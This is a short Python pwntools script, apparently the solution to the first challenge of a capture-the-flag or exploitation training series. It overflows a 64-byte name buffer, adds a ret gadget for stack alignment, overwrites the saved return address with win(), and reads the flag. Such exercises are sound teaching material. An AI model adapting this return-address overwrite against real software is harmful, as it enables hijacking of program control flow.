"""01 ret2win: overflow name[64] in vuln() and overwrite the saved return address with win()."""
from common import start, chall, step, show, done, find_flag, buffer_offset, protections
from pwn import p64, ROP

elf, path, _ = chall("01")
show("protections", protections(elf))
step("Offset from the buffer to the saved return address (from the disassembly of vuln)")
off = buffer_offset(path)
show("offset", off)
ret = ROP(elf).find_gadget(["ret"])[0]          # extra `ret` keeps the stack 16-byte aligned for printf/fopen
show("win()", hex(elf.symbols["win"]))
show("ret gadget (alignment)", hex(ret))
payload = b"A" * off + p64(ret) + p64(elf.symbols["win"])
step(f"Send {len(payload)} bytes: padding + ret + win")
_, io = start("01")
io.sendlineafter(b"name? ", payload)
out = io.recvall(timeout=3)
show("program output", out.decode(errors="replace")[-120:])
done(find_flag(out))
